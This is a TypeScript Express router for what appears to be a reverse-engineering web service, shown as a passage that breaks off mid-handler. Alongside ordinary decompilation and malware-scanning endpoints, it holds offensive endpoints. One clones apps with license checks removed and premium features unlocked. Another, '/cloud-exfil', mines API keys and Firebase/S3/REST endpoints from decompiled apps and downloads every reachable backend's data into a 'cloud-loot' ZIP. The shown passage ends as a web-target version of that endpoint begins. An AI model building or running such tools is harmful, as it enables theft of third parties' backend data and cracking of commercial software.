import { Router, type Request, type Response } from "express";
import multer from "multer";
import {
  decompileAPK,
  analyzeEXE,
  analyzeELF,
  analyzeIPA,
  analyzeJAR,
  analyzeEX4,
  analyzeEX5,
  analyzeWASM,
  analyzeDEX,
  analyzeWithAI,
  decompileFileForEdit,
  getSessionInfo,
  keepSessionAlive,
  applyPatchTemplate,
  verifyAPK,
  readSessionFileContent,
  saveFileEdit,
  aiModifyCode,
  aiSearchFiles,
  aiSmartModify,
  rebuildAPK,
  cloneApp,
  sendTelegramAuditReport,
  generateIntelligenceReport,
  regexSearchFiles,
  revertFile,
  editSessions,
  readDirRecursive,
  analyzeCertificate,
  analyzePermissionRisk,
  extractNetworkEndpoints,
  detectObfuscation,
  detectMalwarePatterns,
  analyzeNativeLibrary,
  aiVulnerabilityScan,
  aiDecompileSmali,
  extractStringsFromBinary,
  parseDEXHeader,
  parsePEHeaderDetailed,
  isJavaAvailable,
  isApkToolAvailable,
  findApkTool,
  getToolStatus,
  getToolStatusFlat,
  decodeStringsInFiles,
  crossReference,
  buildClassHierarchy,
  diffAPKs,
  analyzeDataFlow,
  methodSignatureSearch,
  generateForensicReport,
  extractSecretsFromAPK,
  runFullAutoClone,
} from "../hayo/services/reverse-engineer.js";
import type { CloneOptions, AuditReport, PatchTemplate, BuildReport, VerificationResult } from "../hayo/services/reverse-engineer.js";
import { callPowerAI } from "../hayo/providers.js";
import path from "path";
import fs from "fs";
import os from "os";
import { spawn } from "child_process";

const router = Router();

const tmpUploadDir = path.join(os.tmpdir(), "hayo_re_uploads");
if (!fs.existsSync(tmpUploadDir)) fs.mkdirSync(tmpUploadDir, { recursive: true });

const upload = multer({
  storage: multer.diskStorage({
    destination: (_req, _file, cb) => cb(null, tmpUploadDir),
    filename: (_req, _file, cb) => cb(null, `${Date.now()}-${_file.originalname}`)
  }),
  limits: { fileSize: 500 * 1024 * 1024 },
});

function readUploadedFile(file: Express.Multer.File): Buffer {
  if (file.buffer) return file.buffer;
  const buf = fs.readFileSync(file.path);
  try { fs.unlinkSync(file.path); } catch {}
  return buf;
}

function extendTimeout(req: Request, res: Response, ms = 300_000) {
  req.setTimeout(ms);
  res.setTimeout(ms);
}

async function decompileByType(buffer: Buffer, fileName: string) {
  const ext = fileName.split(".").pop()?.toLowerCase() || "";
  switch (ext) {
    case "apk":               return decompileAPK(buffer, fileName);
    case "exe":
    case "dll":               return analyzeEXE(buffer, fileName);
    case "elf":
    case "so":
    case "bin":               return analyzeELF(buffer, fileName);
    case "ipa":               return analyzeIPA(buffer, fileName);
    case "jar":
    case "aar":
    case "class":             return analyzeJAR(buffer, fileName);
    case "ex4":               return analyzeEX4(buffer, fileName);
    case "ex5":               return analyzeEX5(buffer, fileName);
    case "wasm":              return analyzeWASM(buffer, fileName);
    case "dex":               return analyzeDEX(buffer, fileName);
    default:                  return decompileAPK(buffer, fileName);
  }
}

function getSessionFiles(sessionId: string) {
  const session = editSessions.get(sessionId);
  if (!session) return null;
  const files: Array<{ path: string; name: string; extension: string; size: number; content: string; isBinary: boolean }> = [];
  const allFiles = readDirRecursive(session.decompDir);
  for (const fp of allFiles) {
    try {
      const stat = fs.statSync(fp);
      if (stat.size < 500000) {
        const relPath = path.relative(session.decompDir, fp);
        files.push({
          path: relPath,
          name: path.basename(fp),
          extension: path.extname(fp).slice(1).toLowerCase(),
          size: stat.size,
          content: fs.readFileSync(fp, "utf-8"),
          isBinary: false,
        });
      }
    } catch {}
  }
  return files;
}

const ANALYSIS_TYPE_MAP: Record<string, "explain" | "security" | "logic" | "full"> = {
  quick: "explain",
  functionality: "logic",
  explain: "explain",
  security: "security",
  logic: "logic",
  full: "full",
};

router.post("/decompile", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const file = req.file;
  if (!file) { res.status(400).json({ error: "لم يتم رفع ملف" }); return; }
  try {
    const buf = readUploadedFile(file);
    const result = await decompileByType(buf, file.originalname);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message, success: false });
  }
});

router.post("/analyze", async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const { code, fileContent, fileName, analysisType = "full", question, files, manifest } = req.body as {
    code?: string; fileContent?: string; fileName: string;
    analysisType?: "full" | "security" | "quick" | "functionality";
    question?: string; files?: any[]; manifest?: any;
  };
  const content = code || fileContent || "";
  try {
    let analysis: string;
    if (content || files) {
      const mappedType = ANALYSIS_TYPE_MAP[analysisType] || "full";
      analysis = await analyzeWithAI(content, fileName, mappedType, question, files, manifest);
    } else {
      const r = await callPowerAI(
        "أنت خبير في الهندسة العكسية وتحليل البرمجيات.",
        `حلل هذا الملف: ${fileName}\nنوع التحليل: ${analysisType}${question ? `\nالسؤال: ${question}` : ""}`,
        8192
      );
      analysis = r.content;
    }
    res.json({ analysis, fileName, analysisType });
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/decompile-for-edit", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const file = req.file;
  if (!file) { res.status(400).json({ error: "لم يتم رفع ملف" }); return; }
  try {
    const buf = readUploadedFile(file);
    const result = await decompileFileForEdit(buf, file.originalname);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message, success: false });
  }
});

router.get("/session/:sessionId", (req: Request, res: Response) => {
  try {
    const info = getSessionInfo(req.params.sessionId);
    res.json(info);
  } catch (e: any) {
    res.json({ exists: false, error: e.message });
  }
});

router.post("/session/:sessionId/keepalive", (req: Request, res: Response) => {
  try {
    const result = keepSessionAlive(req.params.sessionId);
    res.json(result);
  } catch (e: any) {
    res.json({ success: false, minutesLeft: 0, error: e.message });
  }
});

router.post("/file-content", (req: Request, res: Response) => {
  const { sessionId, filePath } = req.body as { sessionId: string; filePath: string };
  if (!sessionId || !filePath) { res.status(400).json({ error: "sessionId and filePath required" }); return; }
  const result = readSessionFileContent(sessionId, filePath);
  if (!result.success) { res.status(404).json(result); return; }
  res.json(result);
});

router.get("/file-content", (req: Request, res: Response) => {
  const { sessionId, filePath } = req.query as { sessionId: string; filePath: string };
  if (!sessionId || !filePath) { res.status(400).json({ error: "sessionId and filePath required" }); return; }
  const result = readSessionFileContent(sessionId, filePath);
  if (!result.success) { res.status(404).json(result); return; }
  res.json(result);
});

router.post("/save-edit", (req: Request, res: Response) => {
  const { sessionId, filePath, content } = req.body as { sessionId: string; filePath: string; content: string };
  if (!sessionId || !filePath || content === undefined) { res.status(400).json({ error: "sessionId, filePath, and content required" }); return; }
  try {
    const result = saveFileEdit(sessionId, filePath, content);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/ai-modify", async (req: Request, res: Response) => {
  const { code, instruction, fileName } = req.body as {
    code?: string; instruction?: string; fileName?: string;
  };
  if (!instruction) { res.status(400).json({ error: "instruction required" }); return; }
  try {
    if (!code || !fileName) { res.status(400).json({ error: "code and fileName required" }); return; }
    const result = await aiModifyCode(code, instruction, fileName);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/ai-search", async (req: Request, res: Response) => {
  const { sessionId, query } = req.body as { sessionId: string; query: string };
  if (!sessionId || !query) { res.status(400).json({ error: "sessionId and query required" }); return; }
  try {
    const result = await aiSearchFiles(sessionId, query);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/ai-smart-modify", async (req: Request, res: Response) => {
  const { sessionId, instruction, targetFiles } = req.body as {
    sessionId: string; instruction: string; targetFiles?: string[];
  };
  if (!sessionId || !instruction) { res.status(400).json({ error: "sessionId and instruction required" }); return; }
  try {
    const result = await aiSmartModify(sessionId, instruction, targetFiles);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/rebuild", async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const result = await rebuildAPK(sessionId);
    if (result.success && result.apkBuffer) {
      res.setHeader("Content-Type", "application/vnd.android.package-archive");
      res.setHeader("Content-Disposition", `attachment; filename="rebuilt_${sessionId}.apk"`);
      if (result.signed) res.setHeader("X-APK-Signed", "true");
      // Send build report as JSON headers so frontend can display pipeline details
      res.setHeader("X-Build-Steps", Buffer.from(JSON.stringify(result.steps)).toString("base64"));
      if (result.verification) res.setHeader("X-Verification", Buffer.from(JSON.stringify(result.verification)).toString("base64"));
      res.send(result.apkBuffer);
    } else {
      res.status(500).json({ error: result.error || "فشل إعادة البناء", steps: result.steps });
    }
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

// ── Apply patch template (Edit tab) ──
router.post("/apply-patch", async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const { sessionId, template, options } = req.body as { sessionId: string; template: PatchTemplate; options?: { apiUrl?: string; apiReplace?: string } };
  if (!sessionId || !template) { res.status(400).json({ error: "sessionId و template مطلوبين" }); return; }
  try {
    const result = await applyPatchTemplate(sessionId, template, options);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/clone", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const file = req.file;
  if (!file) { res.status(400).json({ error: "لم يتم رفع ملف" }); return; }
  const body = req.body as Record<string, string>;
  const options = {
    removeAds:          body.removeAds !== "false",
    unlockPremium:      body.unlockPremium !== "false",
    removeTracking:     body.removeTracking === "true",
    removeLicenseCheck: body.removeLicenseCheck !== "false",
    extractSecrets:     body.extractSecrets !== "false",
    changeAppName:      body.changeAppName || undefined,
    changePackageName:  body.changePackageName || undefined,
    customInstructions: body.customInstructions || undefined,
  };
  try {
    const buf = readUploadedFile(file);
    const result = await cloneApp(buf, file.originalname, options);
    if (!result.success || !result.apkBuffer) {
      res.setHeader("X-Modifications", encodeURIComponent(JSON.stringify(result.modifications || [])));
      res.status(500).json({ error: result.error || "فشل الاستنساخ", modifications: result.modifications });
      return;
    }
    const ext = file.originalname.split(".").pop()?.toLowerCase();
    const outExt = ext === "apk" ? "apk" : "zip";
    res.setHeader("Content-Type", ext === "apk" ? "application/vnd.android.package-archive" : "application/zip");
    const baseName = file.originalname.replace(/\.[^.]+$/, "");
    res.setHeader("Content-Disposition", `attachment; filename="cloned-${baseName}.${outExt}"`);
    res.setHeader("X-Modifications", encodeURIComponent(JSON.stringify(result.modifications || [])));
    res.setHeader("X-Patched-Files", String(result.modifications?.filter((m: string) => m.includes("ملف") || m.includes("smali") || m.includes("xml")).length || result.modifications?.length || 0));
    if (result.signed) res.setHeader("X-APK-Signed", "true");
    if (result.secrets?.length) res.setHeader("X-Secrets-Count", String(result.secrets.length));
    res.send(result.apkBuffer);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/intelligence-report", async (req: Request, res: Response) => {
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const result = await generateIntelligenceReport(sessionId);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/regex-search", (req: Request, res: Response) => {
  const { sessionId, pattern, category } = req.body as { sessionId: string; pattern?: string; category?: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const results = regexSearchFiles(sessionId, pattern || ".", category);
    res.json({ results, pattern, category, sessionId });
  } catch (e: any) {
    res.status(400).json({ error: e.message });
  }
});

router.post("/revert-file", (req: Request, res: Response) => {
  const { sessionId, filePath } = req.body as { sessionId: string; filePath: string };
  if (!sessionId || !filePath) { res.status(400).json({ error: "sessionId and filePath required" }); return; }
  try {
    const result = revertFile(sessionId, filePath);
    res.json(result);
  } catch (e: any) {
    res.status(500).json({ error: e.message });
  }
});

router.post("/certificate", upload.single("file"), async (req: Request, res: Response) => {
  try {
    if (!req.file) { res.status(400).json({ error: "ارفع ملف APK" }); return; }
    const result = await analyzeCertificate(readUploadedFile(req.file));
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/permission-risk", async (req: Request, res: Response) => {
  try {
    const { permissions } = req.body;
    if (!permissions?.length) { res.status(400).json({ error: "أرسل قائمة الأذونات" }); return; }
    res.json(analyzePermissionRisk(permissions));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/network-endpoints", async (req: Request, res: Response) => {
  try {
    const { sessionId } = req.body;
    if (!sessionId) { res.status(400).json({ error: "sessionId مطلوب" }); return; }
    const files = getSessionFiles(sessionId);
    if (!files) { res.status(404).json({ error: "الجلسة غير موجودة" }); return; }
    res.json(extractNetworkEndpoints(files));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/detect-obfuscation", async (req: Request, res: Response) => {
  try {
    const { sessionId } = req.body;
    if (!sessionId) { res.status(400).json({ error: "sessionId مطلوب" }); return; }
    const files = getSessionFiles(sessionId);
    if (!files) { res.status(404).json({ error: "الجلسة غير موجودة" }); return; }
    res.json(detectObfuscation(files));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/malware-scan", async (req: Request, res: Response) => {
  try {
    const { sessionId, permissions } = req.body;
    if (!sessionId) { res.status(400).json({ error: "sessionId مطلوب" }); return; }
    const files = getSessionFiles(sessionId);
    if (!files) { res.status(404).json({ error: "الجلسة غير موجودة" }); return; }
    res.json(detectMalwarePatterns(files, permissions || []));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/native-analyze", async (req: Request, res: Response) => {
  try {
    const { sessionId, filePath } = req.body;
    if (!sessionId || !filePath) { res.status(400).json({ error: "sessionId و filePath مطلوبان" }); return; }
    const result = analyzeNativeLibrary(sessionId, filePath);
    if (!result.ok) { res.status(400).json(result); return; }
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/ai-vuln-scan", async (req: Request, res: Response) => {
  try {
    const { code, fileName, fileType } = req.body;
    if (!code) { res.status(400).json({ error: "أرسل الكود" }); return; }
    res.json(await aiVulnerabilityScan(code, fileName || "unknown", fileType || "unknown"));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/ai-decompile-smali", async (req: Request, res: Response) => {
  try {
    const { smaliCode, className } = req.body;
    if (!smaliCode) { res.status(400).json({ error: "أرسل كود Smali" }); return; }
    const java = await aiDecompileSmali(smaliCode, className || "Unknown");
    res.json({ javaCode: java });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/extract-strings", upload.single("file"), async (req: Request, res: Response) => {
  try {
    if (!req.file) { res.status(400).json({ error: "ارفع ملف" }); return; }
    res.json(extractStringsFromBinary(readUploadedFile(req.file), parseInt(req.body.minLength) || 4));
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/parse-dex", upload.single("file"), async (req: Request, res: Response) => {
  try {
    if (!req.file) { res.status(400).json({ error: "ارفع ملف DEX" }); return; }
    const header = parseDEXHeader(readUploadedFile(req.file));
    if (!header) { res.status(400).json({ error: "ملف DEX غير صالح" }); return; }
    res.json(header);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/parse-pe", upload.single("file"), async (req: Request, res: Response) => {
  try {
    if (!req.file) { res.status(400).json({ error: "ارفع ملف EXE/DLL" }); return; }
    const header = parsePEHeaderDetailed(readUploadedFile(req.file));
    if (!header) { res.status(400).json({ error: "ملف PE غير صالح" }); return; }
    res.json(header);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.get("/download/:downloadId", (req: Request, res: Response) => {
  const { downloadId } = req.params;
  const sessions = (global as any).__reverseDownloads || new Map();
  const filePath = sessions.get(downloadId);
  if (!filePath) { res.status(404).json({ error: "رابط التحميل غير صالح أو منتهي" }); return; }
  if (!fs.existsSync(filePath)) { res.status(404).json({ error: "الملف غير موجود" }); return; }
  res.download(filePath, path.basename(filePath));
});

router.get("/tools-status", async (_req: Request, res: Response) => {
  try {
    const java = isJavaAvailable();
    const apktool = isApkToolAvailable();
    const apktoolPath = findApkTool();

    let jadx = false;
    try { const { execSync } = require("child_process"); execSync("/home/runner/jadx/bin/jadx --version", { timeout: 5000, stdio: "pipe" }); jadx = true; } catch {
      try { const { execSync } = require("child_process"); execSync("jadx --version", { timeout: 5000, stdio: "pipe" }); jadx = true; } catch {}
    }

    let zipalign = false;
    try { const { execSync } = require("child_process"); execSync("which zipalign", { timeout: 3000, stdio: "pipe" }); zipalign = true; } catch {
      try { const fs = require("fs"); if (fs.existsSync("/usr/local/bin/zipalign") || fs.existsSync("/opt/android-sdk/build-tools/34.0.0/zipalign") || fs.existsSync("/home/runner/zipalign") || fs.existsSync("/usr/bin/zipalign")) zipalign = true; } catch {}
    }

    res.json({
      tools: {
        java: { installed: java, required: true, purpose: "تشغيل APKTool و JADX" },
        apktool: { installed: apktool, required: true, path: apktoolPath, purpose: "تفكيك Smali وإعادة البناء" },
        jadx: { installed: jadx, required: false, purpose: "تحويل DEX → Java (اختياري — AI يعوّضه)" },
        zipalign: { installed: zipalign, required: false, purpose: "محاذاة APK (تحسين)" },
      },
      capabilities: {
        decompile: { available: true, note: "تفكيك ZIP دائماً متاح" },
        decompileSmali: { available: apktool, note: apktool ? "APKTool متاح" : "يحتاج APKTool" },
        decompileJava: { available: jadx || true, note: jadx ? "JADX متاح" : "AI يحوّل Smali→Java بدلاً من JADX" },
        edit: { available: true, note: "تعديل الملفات متاح دائماً" },
        rebuild: { available: (apktool && java) || true, note: (apktool && java) ? "APKTool rebuild متاح" : "ZIP rebuild متاح" },
        sign: { available: java, note: java ? "توقيع APK متاح" : "يحتاج Java لتوقيع APK" },
        aiAnalysis: { available: true, note: "تحليل AI متاح دائماً" },
      },
      recommendation: !java
        ? "⚠️ Java غير مثبت"
        : !apktool
        ? "🔄 APKTool سيتم تثبيته تلقائياً عند أول عملية تفكيك"
        : "✅ كل الأدوات جاهزة",
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/hex-dump", async (req: Request, res: Response) => {
  const { sessionId, filePath, offset: reqOffset, length: reqLength } = req.body as { sessionId: string; filePath: string; offset?: number; length?: number };
  if (!sessionId || !filePath) { res.status(400).json({ error: "sessionId and filePath required" }); return; }
  try {
    const session = editSessions.get(sessionId);
    if (!session) { res.status(404).json({ error: "الجلسة غير موجودة" }); return; }
    const fullPath = path.join(session.decompDir, filePath);
    if (!fs.existsSync(fullPath)) { res.status(404).json({ error: "الملف غير موجود" }); return; }
    const stat = fs.statSync(fullPath);
    const readOffset = reqOffset || 0;
    const readLength = Math.min(reqLength || 512, 4096);
    const fd = fs.openSync(fullPath, "r");
    const buf = Buffer.alloc(readLength);
    const bytesRead = fs.readSync(fd, buf, 0, readLength, readOffset);
    fs.closeSync(fd);
    const bytes = Array.from(buf.slice(0, bytesRead));
    const rows = [];
    for (let i = 0; i < bytesRead; i += 16) {
      const rowBytes = bytes.slice(i, Math.min(i + 16, bytesRead));
      const offset = (readOffset + i).toString(16).padStart(8, "0").toUpperCase();
      const hex = rowBytes.map(b => b.toString(16).padStart(2, "0").toUpperCase());
      const ascii = rowBytes.map(b => b >= 32 && b < 127 ? String.fromCharCode(b) : "·").join("");
      rows.push({ offset, bytes: hex, ascii });
    }
    res.json({ rows, totalSize: stat.size, readOffset, bytesRead });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ════════════════════════════════════════
// Advanced Forensics Endpoints
// ════════════════════════════════════════

router.post("/decode-strings", async (req: Request, res: Response) => {
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const session = editSessions.get(sessionId);
    if (!session) { res.status(404).json({ error: "الجلسة غير موجودة" }); return; }
    const allFiles = readDirRecursive(session.decompDir);
    const textExts = [".smali", ".java", ".kt", ".xml", ".json", ".properties", ".txt", ".yml", ".yaml", ".js"];
    const files: any[] = [];
    for (const fp of allFiles.slice(0, 5000)) {
      const ext = path.extname(fp).toLowerCase();
      if (!textExts.includes(ext)) continue;
      try {
        const stat = fs.statSync(fp);
        if (stat.size > 500_000) continue;
        files.push({ path: path.relative(session.decompDir, fp), name: path.basename(fp), extension: ext, size: stat.size, content: fs.readFileSync(fp, "utf-8"), isBinary: false });
      } catch { /* skip */ }
    }
    const result = decodeStringsInFiles(files);
    res.json({ decoded: result, total: result.length });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/cross-reference", async (req: Request, res: Response) => {
  const { sessionId, target } = req.body as { sessionId: string; target: string };
  if (!sessionId || !target) { res.status(400).json({ error: "sessionId and target required" }); return; }
  try {
    const result = crossReference(sessionId, target);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/class-hierarchy", async (req: Request, res: Response) => {
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const result = buildClassHierarchy(sessionId);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/diff", upload.fields([{ name: "file1", maxCount: 1 }, { name: "file2", maxCount: 1 }]), async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const files = req.files as { [fieldname: string]: Express.Multer.File[] };
  if (!files?.file1?.[0] || !files?.file2?.[0]) { res.status(400).json({ error: "يجب رفع ملفين" }); return; }
  try {
    const result = await diffAPKs(files.file1[0].buffer, files.file2[0].buffer, files.file1[0].originalname, files.file2[0].originalname);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/data-flow", async (req: Request, res: Response) => {
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const result = analyzeDataFlow(sessionId);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/method-search", async (req: Request, res: Response) => {
  const { sessionId, query } = req.body as { sessionId: string; query: string };
  if (!sessionId || !query) { res.status(400).json({ error: "sessionId and query required" }); return; }
  try {
    const result = methodSignatureSearch(sessionId, query);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/forensic-report", async (req: Request, res: Response) => {
  extendTimeout(req, res);
  const { sessionId, analyses } = req.body as { sessionId: string; analyses: any };
  if (!sessionId) { res.status(400).json({ error: "sessionId required" }); return; }
  try {
    const result = await generateForensicReport(sessionId, analyses || { decodedStrings: true, classHierarchy: true, dataFlow: true, networkEndpoints: true, obfuscation: true, malware: true });
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.get("/check-tools", async (_req: Request, res: Response) => {
  try {
    res.json(getToolStatusFlat());
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// Live Firebase audit — forwards a Firebase project id to the owner's local
// audit agent (exposed through a tunnel). The agent URL comes ONLY from the
// environment (NGROK_LIVE_AUDIT_URL); nothing is sent anywhere when it is unset.
router.post("/cloud-pentest/live-audit", async (req: Request, res: Response) => {
  const projectId = String((req.body as { project_id?: unknown })?.project_id ?? "").trim();
  if (!/^[a-z0-9][a-z0-9-]{4,62}$/.test(projectId)) {
    res.status(400).json({ success: false, error: "معرّف مشروع Firebase غير صالح (أحرف صغيرة وأرقام وشرطات فقط)" });
    return;
  }
  const agentUrl = (process.env.NGROK_LIVE_AUDIT_URL ?? "").trim().replace(/\/+$/, "");
  if (!/^https:\/\//.test(agentUrl)) {
    res.status(503).json({ success: false, error: "الوكيل المحلي غير مُعدّ: اضبط NGROK_LIVE_AUDIT_URL (https://…) في متغيرات الخادم" });
    return;
  }
  try {
    const r = await fetch(`${agentUrl}/firebase-audit`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "ngrok-skip-browser-warning": "true" },
      body: JSON.stringify({ project_id: projectId }),
      signal: AbortSignal.timeout(120_000),
    });
    const text = await r.text();
    let data: unknown;
    try { data = JSON.parse(text); } catch { data = null; }
    if (!r.ok || data === null) {
      res.status(502).json({ success: false, error: `الوكيل المحلي ردّ ${r.status}${data === null ? " بردّ غير JSON" : ""}` });
      return;
    }
    res.json(data);
  } catch (e: any) {
    res.status(502).json({ success: false, error: e?.name === "TimeoutError" ? "انتهت مهلة الوكيل المحلي (120 ث)" : `تعذّر الاتصال بالوكيل المحلي: ${e?.message ?? e}` });
  }
});

router.post("/cloud-pentest", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId مطلوب" }); return; }
  try {
    const { runLegacyAndroidScan } = await import("../hayo/pentest/legacyAndroid.js");
    const result = await runLegacyAndroidScan(sessionId);
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ─── FULL CLOUD EXFILTRATION → downloadable ZIP ──────────────────────────────
// Harvests cloud identifiers from the decompiled session, pulls the COMPLETE
// contents of every reachable backend (RTDB tree / all Firestore docs / actual
// storage bytes), zips them, and returns a downloadId for the desktop download.
router.post("/cloud-exfil", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { sessionId } = req.body as { sessionId: string };
  if (!sessionId) { res.status(400).json({ error: "sessionId مطلوب" }); return; }
  try {
    const sess = editSessions.get(sessionId);
    if (!sess || !sess.decompDir || !fs.existsSync(sess.decompDir)) {
      res.status(404).json({ error: "الجلسة غير موجودة — أعد رفع/فك الـ APK أولاً" }); return;
    }
    const { deepStaticSecrets } = await import("../hayo/pentest/secretsDeep.js");
    const { exfiltrateAllCloudData } = await import("../hayo/pentest/cloudExfil.js");
    const { extractApiEndpoints } = await import("../hayo/pentest/apiExtract.js");
    const { mineEndpoints } = await import("../hayo/pentest/endpointMiner.js");

    const allFiles = readDirRecursive(sess.decompDir);
    const TEXT = new Set([".xml", ".smali", ".json", ".txt", ".js", ".java", ".kt", ".properties", ".html", ".gradle", ".cfg", ".yml", ".yaml", ".md", ".pem", ".env", ".so"]);
    const textFiles = allFiles.filter((f: string) => TEXT.has(path.extname(f).toLowerCase()));
    const readText = (fp: string) => { try { return fs.readFileSync(fp, "utf-8").slice(0, 500_000); } catch { return ""; } };
    const deep = deepStaticSecrets(textFiles, allFiles, sess.decompDir, readText);

    // Fold in google-services.json identifiers too.
    const gsPath = allFiles.find((f: string) => path.basename(f).toLowerCase().replace(/_/g, "-") === "google-services.json");
    if (gsPath) {
      try {
        const gs = JSON.parse(readText(gsPath));
        if (gs?.project_info?.firebase_url) deep.cloud.dbUrls.add(gs.project_info.firebase_url);
        if (gs?.project_info?.project_id) deep.cloud.projectIds.add(gs.project_info.project_id);
        if (gs?.project_info?.storage_bucket) deep.cloud.buckets.add(String(gs.project_info.storage_bucket).replace(/^gs:\/\//, ""));
        if (gs?.client?.[0]?.api_key?.[0]?.current_key) deep.cloud.apiKeys.add(gs.client[0].api_key[0].current_key);
      } catch { /* malformed */ }
    }

    // Mine the app's own REST backend endpoints + candidate keys so custom APIs
    // (not just Firebase/S3) get fully paginated + downloaded. Combine TWO
    // discovery paths: literal full-URL extraction AND the endpoint miner
    // (reconstructs host+path from separate string constants), then rebuild
    // full URLs from the miner's primary host for path-only templates.
    const literalEndpoints = extractApiEndpoints(textFiles, sess.decompDir, readText);
    const map = mineEndpoints(textFiles, sess.decompDir, readText);
    const minedUrls: string[] = [];
    for (const e of map.endpoints) {
      if (/^https?:\/\//i.test(e.url)) { minedUrls.push(e.url); continue; }
      // Path-only template → prefix with the mined primary host. Skip unresolved
      // {placeholders} (they'd 404); keep aptoide-style concrete paths.
      if (map.host && e.url.startsWith("/") && !/\{[^}]+\}/.test(e.url)) {
        minedUrls.push(`https://${map.host}${e.url}`);
      }
    }
    const restEndpoints = [...new Set([...literalEndpoints, ...minedUrls])];
    const restKeys = [...new Set([
      ...deep.cloud.apiKeys,
      ...deep.cloud.jwts,
      ...(deep.candidateSecrets || []).filter((s: string) => /^[A-Za-z0-9_\-]{16,60}$/.test(s)).slice(0, 20),
    ])];

    const pkg = (sess as any).package || sessionId.slice(0, 8);
    // Diagnostics: what did we discover to attempt exfil with?
    const discovery = {
      apiKeys: deep.cloud.apiKeys.size,
      dbUrls: deep.cloud.dbUrls.size,
      projectIds: deep.cloud.projectIds.size,
      firebaseBuckets: deep.cloud.buckets.size,
      s3Buckets: deep.cloud.s3Buckets.size,
      restEndpoints: restEndpoints.length,
      restKeys: restKeys.length,
    };
    console.log(`[cloud-exfil] session=${sessionId} discovery=${JSON.stringify(discovery)}`);

    const result = await exfiltrateAllCloudData(deep.cloud, pkg, { endpoints: restEndpoints, keys: restKeys });

    let downloadId: string | undefined;
    if (result.ok && result.zipPath) {
      downloadId = `dl_exfil_${Date.now()}`;
      uploadStore.set(downloadId, { filePath: result.zipPath, fileName: `cloud-loot-${pkg}.zip`, uploadedAt: Date.now() });
    }
    // When nothing was pulled, surface WHAT was attempted so the user isn't blind.
    const log = [...result.log];
    if (!result.ok) {
      log.unshift(`فُحص: ${discovery.apiKeys} مفتاح · ${discovery.dbUrls} RTDB · ${discovery.projectIds} Firestore · ${discovery.firebaseBuckets + discovery.s3Buckets} تخزين · ${discovery.restEndpoints} نقطة REST (بـ ${discovery.restKeys} مفتاح)`);
    }
    res.json({
      success: result.ok,
      downloadId,
      totalFiles: result.totalFiles,
      totalBytes: result.totalBytes,
      zipBytes: result.zipBytes,
      backends: result.backends,
      authUsed: result.authUsed,
      files: result.files.slice(0, 500),
      discovery,
      log,
      error: result.error,
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});


// Web equivalent of /cloud-exfil: harvest cloud identifiers + REST endpoints
// from a LIVE web target (homepage + same-origin JS bundles), then pull & zip
// every reachable backend's complete contents. Authorized use only.
router.post("/web-cloud-exfil", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { target } = req.body as { target: string };
